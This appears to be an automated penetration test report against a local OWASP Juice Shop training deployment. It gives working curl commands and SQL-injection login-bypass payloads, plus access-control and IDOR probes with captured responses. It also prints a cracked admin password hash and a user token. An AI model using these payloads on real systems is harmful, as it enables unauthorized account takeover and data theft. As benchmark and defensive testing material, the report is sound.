<!-- Northlatch Labs LLC · Wyoming Filing ID 2026-002064040 · Benchmark Proof Pack -->
> **Redacted Verification Artifact** — Produced directly by **Northlatch Sentinel v0.4.0** (`task #3`)
> against isolated local corpus **`bkimminich/juice-shop`** (`sha256:bf5cb00387fe6dee800d8171cd99ede78a9096d59aa88875d39ad48e9558148f`) on **2026-12-04 UTC**.
> Ephemeral session JWTs, bearer headers, cookies, and credential hashes have been replaced with `[REDACTED_*]` placeholders.

# Penetration Test Report — Authorized OWASP Juice Shop v1 benchmark verification audit

- **Task goal**: Map and hunt the highest-signal security weaknesses of the deliberately vulnerable training application at http://juice.bench.local:3000: authentication bypass, injection, broken access control (IDOR, admin surfaces), sensitive data exposure, XSS. Register only findings you can prove with an executed request against the target. This is an authorized benchmark against a deliberately vulnerable local deployment at http://juice.bench.local:3000: everything on juice.bench.local:3000 is in scope and testing is permitted. Capture verbatim HTTP request/response evidence for every finding and report each confirmed weakness via report_finding.
- **Generated at**: 2026-12-04 02:24:32

## Summary

- Confirmed findings: **4**
- Assets: endpoint 171, ip 8, root_domain 15, service 39, subdomain 58

## Findings

### 1. [CRITICAL] Authentication bypass via login SQL injection — admin session without valid credentials

An unauthenticated attacker gains a fully valid administrator session on http://juice.bench.local:3000 without knowing any password: POST /rest/user/login with {"email":"' OR 1=1--","password":"x"} (arbitrary password) returns HTTP 200 with a signed RS256 JWT for user id 1 (admin@juice-sh.op, role=admin); replaying that token as a Bearer header on the auth-gated GET /rest/wallet/balance endpoint returns HTTP 200 (401 without it), proving end-to-end authenticated access as the administrator.

- **Finding record**: #72
- **PoE level**: 3
- **Verification**: Verified
- **Proof**: 4 bound traffic exchange(s)

**PoC / Evidence:**

```
PROOF BASIS: executed-live against http://juice.bench.local:3000; all four exchanges below were captured verbatim by the recording proxy and verified via traffic_get. Mechanism: the unauthenticated login endpoint is SQL-injectable via the email parameter (see companion finding for the injection itself); a crafted email plus an ARBITRARY password ("x" — not the real password) yields a fully valid admin session.

=== STEP 1 — INVALID CREDENTIALS REJECTED (baseline) — traffic 1796350294-0001 ===
REQUEST: POST /rest/user/login, body: {"email":"attacker_probe@nonexistent.invalid","password":"wrongpass123"}
RESPONSE: HTTP 401, "Invalid email or password."

=== STEP 2 — BYPASSED LOGIN MINTS AN ADMIN SESSION — traffic 1796350308-0002 (verbatim) ===
REQUEST:
POST /rest/user/login HTTP/1.1
Host: juice.bench.local:3000
Content-Type: application/json
Content-Length: 37

{"email":"' OR 1=1--","password":"x"}

RESPONSE:
HTTP 200
Content-Type: application/json; charset=utf-8

{"authentication":{"token":"[REDACTED_JWT]","bid":1,"umail":"admin@juice-sh.op"}}

Decoded JWT payload (RS256): {"data":{"id":1,"email":"admin@juice-sh.op","password":"[REDACTED_HASH]","role":"admin","isActive":true},"bid":1,"iat":1796350308} → authenticated as the ADMIN account (id 1) with an arbitrary password.

=== STEP 3 — SESSION ACTUALLY WORKS ON AN AUTH-GATED ENDPOINT ===
GET /rest/wallet/balance WITHOUT token → HTTP 401 {"status":"error","message":"Cannot read properties of undefined (reading 'data')"} (traffic 1796350359-0019)
GET /rest/wallet/balance WITH 'Authorization: Bearer [REDACTED_BEARER] JWT>' → HTTP 200 {"status":"success","data":0} (traffic 1796350359-0020)

=== MEASUREMENT ===
Injected logins returning a valid admin JWT without knowing any password: 3 of 3 payload variants ({"' OR 1=1--"}, {"' or true--"}, {"admin@juice-sh.op'--"}). Token replayed successfully on auth-gated endpoint: 1 of 1 (wallet balance 401→200). Admin session obtained: yes (id=1, admin@juice-sh.op, role=admin). No rate limiting, captcha or account lockout observed across 8 login attempts.

=== REPRODUCTION COMMANDS ===
curl -s -X POST http://juice.bench.local:3000/rest/user/login -H "Content-Type: application/json" -d '{"email":"'"'"' OR 1=1--","password":"x"}'
curl -s http://juice.bench.local:3000/rest/wallet/balance -H "Authorization: Bearer [REDACTED_BEARER]"
```

**Confidence rationale**:

The attacker goal — an authenticated session for an existing account without its password — was achieved end-to-end and measured: the arbitrary password "x" cannot be the admin's real password (baseline 401 for other invalid pairs), yet the server minted a valid admin RS256 JWT, and that exact token, replayed on an auth-gated endpoint, flipped the response from 401 to 200. The verbatim captured exchanges rule out a benign explanation such as a generic error page or a demo token.

**Counterevidence**:

A non-injected login with invalid credentials (attacker_probe@nonexistent.invalid / wrongpass123) returned 401, so the server does discriminate invalid credentials normally — the bypass is specific to the manipulated query. The bypassed token was only replayed against a read-only auth-gated endpoint (GET /rest/wallet/balance) to prove session validity; no admin-only endpoints or state changes were exercised (those are separate intents), so this finding claims authentication-as-admin, not yet enumerated admin-surface impact.

The evidence has changed; the detailed report needs updating.

**Detailed report:**

# Authentication bypass on `POST /rest/user/login` — full admin session without any password

## Overview

The unauthenticated login endpoint `POST /rest/user/login` of the OWASP Juice Shop instance at **http://juice.bench.local:3000** hands any remote attacker a fully valid **administrator session** for the cost of one crafted request: submitting `{"email":"' OR 1=1--","password":"x"}` — where `"x"` is an **arbitrary password that is not any account's real password** — returns HTTP 200 with a server-signed **RS256 JWT for user id 1 (`admin@juice-sh.op`, `role=admin`)**. Replaying that exact token as an `Authorization: Bearer` header on the auth-gated `GET /rest/wallet/balance` endpoint flips the response from 401 to 200, proving end-to-end authenticated access as the administrator. (The SQL-injection defect in the `email` parameter that enables this is tracked as the companion finding **71 / node 480**; this report covers the authentication-bypass outcome.)

## Impact

Worst case, in business terms: the application's entire trust model collapses for one request.

- **Unauthenticated full account takeover of the highest-privilege account.** Any party who can reach the login endpoint becomes the administrator. Every capability gated behind authentication — and behind the `admin` role (user administration, order/basket data, feedback moderation, product management) — becomes reachable. Per the counterevidence recorded with this finding, admin-only endpoints and state-changing actions were **not** exercised here (they are separate work items): this finding claims, and proves, *authentication-as-admin*.
- **Credential material leaked as a side effect.** The minted JWT embeds the admin's full account record, including the password hash `0192023a7bbd73250516f069df18b500`. Verified locally during this audit: that hash is the unsalted **MD5 of `admin123`** (`md5sum` of `admin123` reproduces it exactly), i.e. the leaked hash is trivially crackable offline.
- **No compensating controls observed:** across 8 login attempts there was no rate limiting, no captcha, and no account lockout, so the bypass can be repeated at will and combined with brute-force abuse.
- **Severity: critical.** Rationale: unauthenticated and pre-authentication reachable; trivially reproducible (deterministic, 3 of 3 payload variants); yields the application's top-privilege account; the resulting token was proven live on an auth-gated endpoint; and nothing throttles or detects the attack.

## Measured impact

All numbers from the executed-live run against http://juice.bench.local:3000 (2026-12-04, every cited exchange captured verbatim by the recording proxy and bound to this finding):

- Injected logins that returned a valid admin JWT **without any valid password: 3 of 3** email-field payload variants (`' OR 1=1--`, `' or true--`, `admin@juice-sh.op'--`).
- Password-field injection (negative control): **0 of 1** — HTTP 401, confirming the bypass rides only the `email` parameter.
- Baseline discrimination: non-injected invalid credentials (`attacker_probe@nonexistent.invalid` / `wrongpass123`) rejected **1 of 1** (HTTP 401) — the server does enforce credentials normally; the bypass is specific to the manipulated query.
- Token replay on the auth-gated `GET /rest/wallet/balance`: **1 of 1** — 401 without token → 200 with the bypassed token.
- Admin session obtained: **yes** — id=1, `admin@juice-sh.op`, `role=admin`, plus `bid:1` / `umail` echoed by the server.
- What the defense blocked: **nothing** — no rate limit, captcha, or lockout observed across 8 login attempts.
- What was *not* attempted (deliberately, per this finding's scope): enumeration of admin-only endpoints and state changes; measured admin-surface impact is therefore **not yet quantified**.
- Proof basis: **executed live** against the target (not lab/static).

## Affected scope

- **Target / asset:** http://juice.bench.local:3000 — OWASP Juice Shop (deliberately vulnerable benchmark deployment), as deployed on 2026-12-04.
- **Vulnerable endpoint:** `POST /rest/user/login` (asset 691) — injectable parameter: JSON body field **`email`** (the `password` field is *not* injectable — verified by negative control).
- **Impact surface:** all endpoints that authenticate via the JWT minted by this login, demonstrated on `GET /rest/wallet/balance` (asset 695, `Authorization` header).
- **Affected account:** the first row of `Users` — id 1, `admin@juice-sh.op`, role `admin` (deterministically selected by the `1=1` tautology).

## Reproduction steps

All steps executed live; steps 1–4 correspond to the four traffic snapshots bound to this finding (bindings 6, 7, 8, 9 in reproduction order).

**Step 1 — Baseline: invalid credentials are normally rejected** (binding 6, traffic `1796350294-0001`)

```bash
curl -s -i -X POST http://juice.bench.local:3000/rest/user/login \
  -H "Content-Type: application/json" \
  -d '{"email":"attacker_probe@nonexistent.invalid","password":"wrongpass123"}'
```
→ `HTTP 401`, body: `Invalid email or password.`

**Step 2 — Bypassed login with an ARBITRARY password** (binding 7, traffic `1796350308-0002`)

```bash
curl -s -i -X POST http://juice.bench.local:3000/rest/user/login \
  -H "Content-Type: application/json" \
  -d '{"email":"'\"'\"' OR 1=1--","password":"x"}'
```
→ `HTTP 200`, `Content-Type: application/json`, body: `{"authentication":{"token":"<RS256 JWT>","bid":1,"umail":"admin@juice-sh.op"}}` (full verbatim body under *Evidence*).

**Step 3 — Decode the minted token (optional, offline)**

```bash
printf '%s' "<token>" | cut -d. -f2 | tr '_-' '/+' | base64 -d
```
→ `{"data":{"id":1,"email":"admin@juice-sh.op","password":"[REDACTED_HASH]","role":"admin",...},"bid":1,"iat":1796350308}` — authenticated as the ADMIN account with the throwaway password `"x"`.

**Step 4 — Prove the session works on an auth-gated endpoint** (bindings 8 and 9, traffic `1796350359-0019` / `1796350359-0020`)

```bash
curl -s -i http://juice.bench.local:3000/rest/wallet/balance
curl -s -i http://juice.bench.local:3000/rest/wallet/balance \
  -H "Authorization: Bearer [REDACTED_BEARER]"
```
→ without token: `HTTP 401` `{"status":"error","message":"Cannot read properties of undefined (reading 'data')"}`; with token: `HTTP 200` `{"status":"success","data":0}`.

**Step 5 — Confirm robustness (measurement)**: repeat step 2 with the email payloads `' or true--` and `admin@juice-sh.op'--` (both also return 200 + admin JWT: 3 of 3), and with the injection moved into the `password` field instead (returns 401 — negative control; captured as traffic `1796350349-0017`, variant-payload records `1796350349-0013/-0014/-0015`).

## Evidence

Four verbatim traffic snapshots are bound to this finding (version 1), in reproduction order:

| Binding | Role | Traffic ID | Exchange |
|---|---|---|---|
| 6 | baseline | `1796350294-0001` | `POST /rest/user/login` non-injected invalid creds → **401** `Invalid email or password.` |
| 7 | proof | `1796350308-0002` | `POST /rest/user/login` `{"email":"' OR 1=1--","password":"x"}` → **200** + admin RS256 JWT |
| 8 | verification | `1796350359-0019` | `GET /rest/wallet/balance` without token → **401** (the access-control gate the token must pass) |
| 9 | proof | `1796350359-0020` | `GET /rest/wallet/balance` with `Bearer <bypassed admin JWT>` → **200** `{"status":"success","data":0}` |

**Binding 7 — verbatim request (as sent):**

```http
POST /rest/user/login HTTP/1.1
Host: juice.bench.local:3000
Content-Type: application/json
Content-Length: 37

{"email":"' OR 1=1--","password":"x"}
```

**Binding 7 — verbatim response body (HTTP 200, `application/json; charset=utf-8`, 784 bytes):**

```json
{"authentication":{"token":"[REDACTED_JWT]
```

_Detailed report truncated at 8 KiB; read the full text from the finding record._

### 2. [CRITICAL] SQL injection in POST /rest/user/login (email parameter)

The unauthenticated login endpoint POST /rest/user/login on http://juice.bench.local:3000 concatenates the JSON email parameter into its SQL query without sanitization: submitting {"email":"' OR 1=1--","password":"x"} alters the query to match the first row (the admin account) and returns HTTP 200 with a signed RS256 JWT for user id 1, admin@juice-sh.op, role=admin, while a non-injected request with the same arbitrary password returns 401 "Invalid email or password."

- **Finding record**: #71
- **PoE level**: 4
- **Verification**: Verified
- **Proof**: 5 bound traffic exchange(s)

**PoC / Evidence:**

```
PROOF BASIS: executed-live against http://juice.bench.local:3000; verbatim request/response captured by the recording proxy (traffic IDs cited below, all verified via traffic_get).

=== BASELINE (normal control) — traffic 1796350294-0001 ===
REQUEST:
POST /rest/user/login HTTP/1.1
Host: juice.bench.local:3000
Content-Type: application/json
{"email":"attacker_probe@nonexistent.invalid","password":"wrongpass123"}
RESPONSE: HTTP 401 (Content-Type: text/html), body: "Invalid email or password."

=== PROOF — traffic 1796350308-0002 (verbatim) ===
REQUEST:
POST /rest/user/login HTTP/1.1
Host: juice.bench.local:3000
Content-Type: application/json
Content-Length: 37

{"email":"' OR 1=1--","password":"x"}

RESPONSE:
HTTP 200
Content-Type: application/json; charset=utf-8
Content-Length: 784

{"authentication":{"token":"[REDACTED_JWT]","bid":1,"umail":"admin@juice-sh.op"}}

Decoded JWT payload (RS256): {"data":{"id":1,"username":"","email":"admin@juice-sh.op","password":"[REDACTED_HASH]","role":"admin","isActive":true,...},"bid":1,"iat":1796350308} — the query was altered to match the admin row and mint an admin token.

=== MEASUREMENT ===
Email-field SQLi payload variants returning a valid admin JWT (HTTP 200): 3 of 3 —
1) {"email":"' OR 1=1--","password":"x"} → 200 (traffic 1796350308-0002)
2) {"email":"' or true--","password":"x"} → 200 (traffic 1796350349-0013)
3) {"email":"admin@juice-sh.op'--","password":"x"} → 200, comments out the password clause entirely (traffic 1796350349-0015)
Password-field injection attempts rejected: 1 of 1 → 401 (traffic 1796350349-0017). No input filtering/WAF observed — all payloads passed verbatim.

=== REPRODUCTION COMMAND ===
curl -s -i -X POST http://juice.bench.local:3000/rest/user/login -H "Content-Type: application/json" -d '{"email":"'"'"' OR 1=1--","password":"x"}'
```

**Confidence rationale**:

The 401 baseline for invalid credentials rules out the benign explanation that the endpoint returns tokens for any input; only the SQL-injected email payload flips the response to 200, and the password-field injection control (401) confirms the email parameter is the injection point. The response itself, captured verbatim through the recording proxy, contains the forged-query outcome: an RS256-signed admin JWT and umail=admin@juice-sh.op.

**Counterevidence**:

Injection in the password parameter was rejected: POST /rest/user/login with {\"email\":\"admin@juice-sh.op\",\"password\":\"' OR 1=1--\"} returned HTTP 401 'Invalid email or password.' (traffic 1796350349-0017) — the password is transformed before the query, so only the email parameter is injectable. A non-injected email (attacker_probe@nonexistent.invalid) with a wrong password also returned 401, confirming error-based discrimination between injected and benign requests.

The evidence has changed; the detailed report needs updating.

**Detailed report:**

# SQL Injection in `POST /rest/user/login` (email parameter) — unauthenticated authentication as administrator

**Finding:** task #3, node 480 / finding_id 71 · vulnclass `sqli` · severity **critical** · state confirmed · work#1 (intent 475)
**Target:** http://juice.bench.local:3000 (OWASP Juice Shop v1 benchmark, asset 687) · endpoint asset 691
**Proof basis:** executed live against the target; all cited traffic captured verbatim by the recording proxy and bound to this finding (evidence version 1, 5 bindings).

## Overview

The unauthenticated login endpoint `POST /rest/user/login` on http://juice.bench.local:3000 concatenates the JSON `email` parameter into its SQL authentication query without sanitization: submitting `{"email":"' OR 1=1--","password":"x"}` (any password) rewrites the query's WHERE clause to match the first row of the Users table — the administrator — and the server responds HTTP 200 with a server-signed RS256 JWT for user id 1 (`admin@juice-sh.op`, `role=admin`), while the same request without the injection returns 401 `Invalid email or password.`

## Impact

- **Full administrator takeover with zero credential knowledge.** The server itself mints and signs a valid RS256 admin-session token in response to attacker-crafted input. With that token an attacker reaches every admin-gated surface (the `/#/administration` backend APIs, user/order/feedback data) as the administrator. The end-to-end usability of the minted token is proven in the companion finding (node 481 / finding_id 72, `broken_authentication`): replayed as `Authorization: Bearer [REDACTED_BEARER] on `GET /rest/wallet/balance` it flips 401 → 200 `{"status":"success","data":0}`.
- **Admin credential material disclosure.** The forged login response embeds the entire admin row in the JWT, including the unsalted MD5 password hash `0192023a7bbd73250516f069df18b500`, which verifies locally as md5("admin123") (fact node 479) — the plaintext admin password is recoverable from a single unauthenticated request.
- **Query-level database manipulation.** Boolean manipulation of the WHERE clause is confirmed (3 of 3 payloads). The same injection point is the natural vector for further UNION/boolean-based extraction; that was **not** exercised here and remains unverified in this finding.

**Severity: critical** — network-reachable, unauthenticated, single trivial request, deterministic success, complete administrative compromise of the application and disclosure of the admin password hash.

## Measured impact

All numbers come from the captured, bound traffic (IDs in Evidence); proof basis = executed live.

- Email-field SQLi payload variants returning HTTP 200 + an admin JWT: **3 of 3** — `' OR 1=1--`, `' or true--`, `admin@juice-sh.op'--` (the last comments out the password predicate entirely).
- Password-field injection attempts that succeeded: **0 of 1** — `{"email":"admin@juice-sh.op","password":"' OR 1=1--"}` → 401 (the password is transformed before the query; `email` is the sole injection point).
- Baseline non-injected invalid logins rejected: **1 of 1** → 401 `Invalid email or password.` (rules out the benign explanation that the endpoint hands out tokens for any input).
- Data extracted in the single 784-byte proof response: the full admin record — 12 fields (id, username, email, MD5 password hash, role, deluxeToken, lastLoginIp, profileImage, totpSecret, isActive, createdAt, updatedAt) — plus `bid`, `umail`, and a signed RS256 session token.
- Defenses observed on the endpoint: input filtering/WAF — **0 of 3 payloads filtered** (all passed verbatim); rate limiting / captcha / lockout — **0 of 8 login POSTs in the session throttled**; the only effective control was the password pre-hashing, which blocked the password-field injection.
- Not measured here: database-wide extraction (UNION/stacked queries) and admin-surface actions — deliberately left to other intents, so database read/write beyond the returned row is plausible but unverified.

## Affected scope

- Asset: http://juice.bench.local:3000 (asset 687) — OWASP Juice Shop v1 benchmark deployment.
- Interface: `POST /rest/user/login` (asset 691) — unauthenticated, JSON body `{email, password}`.
- Parameter: `email` — injectable; `password` — not injectable (hashed before the query).
- Preconditions: none; network reachability of the host is sufficient.
- Version scope: this deployment as tested on 2026-12-04. The defect is in the login query construction, so any deployment sharing that code path is affected.

## Reproduction steps

1. **Baseline (control)** — verify invalid credentials are rejected:
   ```bash
   curl -s -i -X POST http://juice.bench.local:3000/rest/user/login \
     -H "Content-Type: application/json" \
     -d '{"email":"attacker_probe@nonexistent.invalid","password":"wrongpass123"}'
   ```
   → `HTTP 401`, body `Invalid email or password.`
2. **Inject the email parameter** with an arbitrary password:
   ```bash
   curl -s -i -X POST http://juice.bench.local:3000/rest/user/login \
     -H "Content-Type: application/json" \
     -d '{"email":"'"'"' OR 1=1--","password":"x"}'
   ```
   → `HTTP 200` (application/json), body `{"authentication":{"token":"eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9…","bid":1,"umail":"admin@juice-sh.op"}}`
3. **Decode the JWT** middle segment (base64url): payload shows `"id":1,"email":"admin@juice-sh.op","password":"[REDACTED_HASH]","role":"admin"` — authenticated as the administrator with an arbitrary password.
4. **Confirm systematic injection** with variants (both → 200 + same admin JWT): `{"email":"' or true--","password":"x"}` and `{"email":"admin@juice-sh.op'--","password":"x"}`.
5. **Negative control** (localizes the injection point): `{"email":"admin@juice-sh.op","password":"' OR 1=1--"}` → 401.
6. *(Optional, companion finding 72)* replay the token: `curl -s http://juice.bench.local:3000/rest/wallet/balance -H "Authorization: Bearer [REDACTED_BEARER]"` → 200.

## Evidence

Five exchanges, bound to this finding (finding_id 71, evidence version 1) in reproduction order; each verified verbatim via `traffic_get` / `get_finding_traffic`. Requests were sent with curl 7.88.1 through the recording proxy.

**1. Baseline — traffic `1796350294-0001` (role: baseline).** Request (Content-Length 72):
```
POST /rest/user/login HTTP/1.1
Host: juice.bench.local:3000
Content-Type: application/json

{"email":"attacker_probe@nonexistent.invalid","password":"wrongpass123"}
```
Response: `HTTP 401` (text/html; charset=utf-8, Content-Length 26):
```
Invalid email or password.
```

**2. Proof — traffic `1796350308-0002` (role: proof).** Request (Content-Length 37):
```
POST /rest/user/login HTTP/1.1
Host: juice.bench.local:3000
Content-Type: application/json
Content-Length: 37

{"email":"' OR 1=1--","password":"x"}
```
Response: `HTTP 200` (application/json; charset=utf-8, Content-Length 784, `Etag: W/"310-wdY1CFOyWixXgg/r/q2G+nPz6d4"`, `Date: Fri, 04 Dec 2026 02:11:48 GMT`):
```
{"authentication":{"token":"[REDACTED_JWT]","bid":1,"umail":"admin@juice-sh.op"}}
```
JWT payload decoded offline (base64url of the middle segment):
```
{"data":{"id":1,"username":"","email":"admin@juice-sh.op","password":"[REDACTED_HASH]","role":"admin","deluxeToken":"","lastLoginIp":"","profileImage":"assets/public/images/uploads/defaultAdmin.png","totpSecret":"","isActive":true,"createdAt":"2026-12-04 02:07:03.693 +00:00","updatedAt":"2026-1
```

_Detailed report truncated at 8 KiB; read the full text from the finding record._

### 3. [HIGH] Broken access control: admin-only REST endpoints (/api/Users, /rest/user/authentication-details/, /api/Complaints, /api/Recycles, /api/Feedbacks, /rest/admin/application-version) return admin data to a non-admin customer JWT

On http://juice.bench.local:3000, the admin-only REST endpoints backing the /#/administration UI lack an admin-role check: a self-registered customer (user id 26, role customer) with only its own JWT reads the entire user directory (25 users incl. 6 admin accounts, emails, roles, deluxe tokens) via GET /api/Users and every user's credential record (email, role, totpSecret, lastLoginTime; passwords masked) via GET /rest/user/authentication-details/?email=..., plus GET /api/Complaints, /api/Recycles, /api/Feedbacks and /rest/admin/application-version all return 200 with data. Unauthenticated requests get 401 and sibling admin endpoints (GET /api/SecurityAnswers → 401, GET /rest/order-history/orders → 403) enforce authorization with the same token, proving the admin-role check is selectively missing. 7 of 9 probed admin-surface endpoints were reachable.

- **Finding record**: #74
- **PoE level**: 0
- **Verification**: Unverified
- **Proof**: 11 bound traffic exchange(s)

**PoC / Evidence:**

```
Executed live against http://juice.bench.local:3000 (proof basis: executed-live; all requests/responses captured verbatim by the recording proxy, IDs listed below in reproduction order).

Attacker context: the account used for every request below is the self-registered plain customer n0tadmin476@juice-sh.op (user id 26, role "customer"). Its JWT payload base64-decodes to {"data":{"id":26,"email":"n0tadmin476@juice-sh.op","role":"customer",...},"bid":6} — provably a NON-ADMIN token. These endpoints back the /#/administration UI (discovered from main.js service callsites: UserService host /api/Users with find()→GET /rest/user/authentication-details/, plus Complaints/Recycles/Feedbacks/application-version services).

PROOF 1 — admin user-management directory (GET /api/Users):
$ curl http://juice.bench.local:3000/api/Users -H "Authorization: Bearer [REDACTED_BEARER] JWT>"
→ HTTP 200 (Content-Length: 7198)
{"status":"success","data":[{"id":1,"username":"","email":"admin@juice-sh.op","role":"admin",...},{"id":2,...,"email":"jim@juice-sh.op","role":"customer",...},{"id":4,"username":"bkimminich","email":"bjoern.kimminich@gmail.com","role":"admin",...},{"id":5,...,"email":"ciso@juice-sh.op","role":"deluxe","deluxeToken":"d715c2c75d4a42d3825a050e0a0163c1959b51165373f17bd8eed7b1e05bf20d",...},{"id":6,"email":"support@juice-sh.op","role":"admin",...},{"id":9,"email":"J12934@juice-sh.op","role":"admin",...},{"id":10,"username":"wurstbrot","email":"wurstbrot@juice-sh.op","role":"admin",...},... 25 users total, including 6 admin accounts, customer emails, roles, deluxe tokens, profile image paths ...]}
Measurement: full directory of 25 users (incl. the test account itself) returned to a customer; 7198 bytes.

PROOF 2 — admin user-credential search (GET /rest/user/authentication-details/):
$ curl "http://juice.bench.local:3000/rest/user/authentication-details/?email=admin@juice-sh.op" -H "Authorization: Bearer [REDACTED_BEARER] JWT>"
→ HTTP 200 (Content-Length: 9317)
{"status":"success","data":[{"id":1,"email":"admin@juice-sh.op","password":"********************************","role":"admin","totpSecret":"","lastLoginTime":1796350349,...},{"id":2,"email":"jim@juice-sh.op","password":"********************************","role":"customer",...},... every user's email, role, totpSecret field and lastLoginTime ...]}
The ?email= filter is ignored — the whole credential table is returned; password values are masked by the sanitizer (see counterevidence), but the endpoint and dataset are the administration UI's credential view.

Verification — further admin-only surfaces with the same customer JWT (all HTTP 200 with data):
GET /api/Users/1 → 200 {"status":"success","data":{"id":1,"email":"admin@juice-sh.op","role":"admin",...}}
GET /api/Complaints → 200 (219B); GET /api/Recycles → 200 (76B); GET /api/Feedbacks → 200 (1734B); GET /rest/admin/application-version → 200.
Overall measurement: 7 of 9 probed admin-surface endpoints served data to the non-admin token.

Authorization boundary checks:
$ curl http://juice.bench.local:3000/api/Users            (no Authorization header) → HTTP 401 UnauthorizedError: No Authorization header was found
$ curl "http://juice.bench.local:3000/rest/user/authentication-details/" (no header) → HTTP 401
GET /api/SecurityAnswers with the customer token → HTTP 401; GET /rest/order-history/orders with the customer token → HTTP 403.
So authentication is enforced everywhere and the admin-role check exists on sibling endpoints — it is simply missing on the six affected endpoints.

Traffic records (recording proxy, host juice.bench.local:3000):
- 1796350425-0022 — POST /rest/user/login → 200, issues the non-admin customer JWT used in all requests [supporting]
- 1796350476-0040 — GET /api/Users → 200, 7198B full user directory incl. admin accounts and deluxe tokens [proof]
- 1796350476-0042 — GET /rest/user/authentication-details/?email=admin@juice-sh.op → 200, 9317B all-user credentials data [proof]
- 1796350476-0041 — GET /api/Users/1 → 200, admin account record [verification]
- 1796350476-0043 — GET /api/Complaints → 200, admin complaints surface [verification]
Reproduction commands kept above; artifacts in /app/data/tasks/3/i476 (token.txt, resp_admin_*.json, resp_api_Users*.json).
```

**Confidence rationale**:

The requests carry only the self-registered customer's signed JWT (payload id 26, role customer) — no admin credential is present anywhere in the PoC — and the responses contain the administration surface's data (entire user directory with 6 admin accounts, the user-credential search results). Unauthenticated requests to the same URLs return 401 and two sibling admin endpoints (SecurityAnswers, /rest/order-history/orders) correctly return 401/403 for the same token, which rules out both "public by design" and "the app has no authz layer at all": the admin-role check is simply missing on these endpoints.

**Counterevidence**:

Password values in the authentication-details response are masked as "********************************" by a response sanitizer, so raw password hashes were not obtained via this path; two admin-surface endpoints DO enforce authorization for the same customer token (GET /api/SecurityAnswers → 401 "Error: Blocked illegal access to sensitive resource", GET /rest/order-history/orders → 403), showing the app has an authz layer these six endpoints lack. All testing was read-only GETs; no admin object was created, modified or deleted.

### 4. [MEDIUM] IDOR: GET /rest/basket/{id} leaks other users' baskets to any authenticated customer

On http://juice.bench.local:3000, GET /rest/basket/{id} performs no object-ownership check: a self-registered customer (user id 26, own basket id 6, role customer) can read any other user's shopping basket by requesting its id. All 5 foreign basket ids probed (bids 1–5, owned by UserId 1/11/16…) returned HTTP 200 with full contents (products, quantities, prices, coupons), while the identical request without a token returns 401 — authentication is enforced but the requested basket id is never compared to the session's basket.

- **Finding record**: #73
- **PoE level**: 0
- **Verification**: Unverified
- **Proof**: 6 bound traffic exchange(s)

**PoC / Evidence:**

```
Executed live against http://juice.bench.local:3000 (proof basis: executed-live; all requests/responses captured verbatim by the recording proxy, IDs listed below in reproduction order).

1) Attacker setup — self-registered plain customer account (no admin rights):
$ curl -X POST http://juice.bench.local:3000/api/Users/ -H 'Content-Type: application/json' -d '{"email":"n0tadmin476@juice-sh.op","password":"N0tAdmin!476x","passwordRepeat":"N0tAdmin!476x","role":"customer"}'
→ HTTP 201 {"status":"success","data":{... "id":26, "email":"n0tadmin476@juice-sh.op","role":"customer" ...}}

2) Login (customer JWT; own basket id 6):
$ curl -X POST http://juice.bench.local:3000/rest/user/login -d '{"email":"n0tadmin476@juice-sh.op","password":"N0tAdmin!476x"}'
→ HTTP 200 {"authentication":{"token":"eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9...","bid":6,"umail":"n0tadmin476@juice-sh.op"}}
JWT payload (base64-decoded) = {"data":{"id":26,"email":"n0tadmin476@juice-sh.op","role":"customer",...},"bid":6,...}

3) BASELINE — attacker's own basket:
$ curl http://juice.bench.local:3000/rest/basket/6 -H "Authorization: Bearer [REDACTED_BEARER] JWT>"
→ HTTP 200 {"status":"success","data":{"id":6,"coupon":null,"UserId":26,"createdAt":"...","Products":[]}}

4) IDOR PROOF — another user's basket (admin's, UserId 1) with the same customer JWT:
$ curl http://juice.bench.local:3000/rest/basket/1 -H "Authorization: Bearer [REDACTED_BEARER] JWT>"
→ HTTP 200 (Content-Length: 1994)
{"status":"success","data":{"id":1,"coupon":null,"UserId":1,"createdAt":"2026-12-04T02:07:05.085Z","updatedAt":"2026-12-04T02:07:05.085Z","Products":[{"id":1,"name":"Apple Juice (1000ml)","description":"The all-time classic.","price":1.99,"deluxePrice":0.99,"image":"apple_juice.jpg",...,"BasketItem":{"ProductId":1,"BasketId":1,"id":1,"quantity":2,...}},{"id":2,"name":"Orange Juice (1000ml)","price":2.99,...},{"id":3,"name":"Eggfruit Juice (500ml)","price":8.99,...}]}}
— the response explicitly shows UserId 1 ≠ 26: another user's object returned to the customer.

5) Reproduction on further foreign ids (measurement: 5 of 5 other-user baskets leaked; own basket = bid 6):
GET /rest/basket/2 → HTTP 200, resp_len 793; GET /rest/basket/3 → HTTP 200, resp_len 793; GET /rest/basket/4 → HTTP 200, UserId 11; GET /rest/basket/5 → HTTP 200, resp_len 1415, UserId 16. Nonexistent ids: GET /rest/basket/7, /rest/basket/8 → HTTP 200 {"data":null}.

6) Authorization boundary check (rules out "public endpoint" benign explanation):
$ curl http://juice.bench.local:3000/rest/basket/1   (no Authorization header)
→ HTTP 401 UnauthorizedError: No Authorization header was found
So authentication is enforced; what is missing is the ownership check between the session's bid (6) and the requested basket id.

Traffic records (recording proxy, host juice.bench.local:3000):
- 1796350425-0022 — POST /rest/user/login → 200, issues the customer JWT/bid 6 used in all PoC requests (attacker is a plain customer) [supporting]
- 1796350452-0026 — GET /rest/basket/6 → 200, UserId 26, empty (own basket baseline) [baseline]
- 1796350452-0027 — GET /rest/basket/1 → 200, UserId 1, 3 products with quantities/prices (IDOR proof) [proof]
- 1796350452-0028 — GET /rest/basket/2 → 200, foreign basket (reproduction) [verification]
- 1796350516-0053 — GET /rest/basket/5 → 200, UserId 16, resp_len 1415 (reproduction) [verification]
Reproduction commands kept above; artifacts in /app/data/tasks/3/i476 (token.txt, resp_*.json, login.json).
```

**Confidence rationale**:

The same signed customer JWT (payload decodes to id 26, role customer, bid 6) authorizes retrieval of basket 6 (UserId 26) and of baskets 1–5 (UserId 1/11/16 ≠ 26) with full contents; without any token the identical URL returns 401, which rules out an intentionally public API — the only remaining explanation is a missing ownership check on the requested basket id.

**Counterevidence**:

GET /api/Cards/{1..5} and GET /api/Addresss/{1..5} (other users' saved cards/addresses) are blocked with HTTP 400 "Malicious activity detected" — the app has an anti-IDOR guard on those objects but none on baskets; nonexistent basket ids 7,8 return {"data":null} rather than an error; GET /rest/wallet/balance has no id parameter (own balance only); GET /rest/order-history/orders is 403 for the customer token. No data was modified and no other user's basket was altered during testing (read-only GETs).

## Coverage gaps

